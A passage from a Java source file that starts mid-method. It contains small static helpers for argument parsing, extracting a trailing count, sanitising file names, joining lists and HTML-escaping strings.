        for (String o : options) if (value.equals(o)) return true;
        return false;
    }

    private static String arg(String raw) {
        int space = raw.indexOf(' ');
        return space < 0 ? "" : raw.substring(space + 1).trim();
    }

    private static int extractCount(String lower, int def) {
        StringBuilder digits = new StringBuilder();
        for (int i = lower.length() - 1; i >= 0; i--) {
            char ch = lower.charAt(i);
            if (Character.isDigit(ch)) digits.insert(0, ch);
            else if (digits.length() > 0) break;
        }
        if (digits.length() == 0) return def;
        try {
            return Integer.parseInt(digits.toString());
        } catch (Exception e) {
            return def;
        }
    }

    private static String safeName(String original, String fallback) {
        if (original == null || original.trim().isEmpty()) return fallback;
        return original.replaceAll("[^A-Za-z0-9._-]", "_");
    }

    private static String join(List<String> list) {
        StringBuilder sb = new StringBuilder();
        for (String v : list) {
            if (sb.length() > 0) sb.append(", ");
            sb.append(v);
        }
        return sb.toString();
    }

    static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }
}
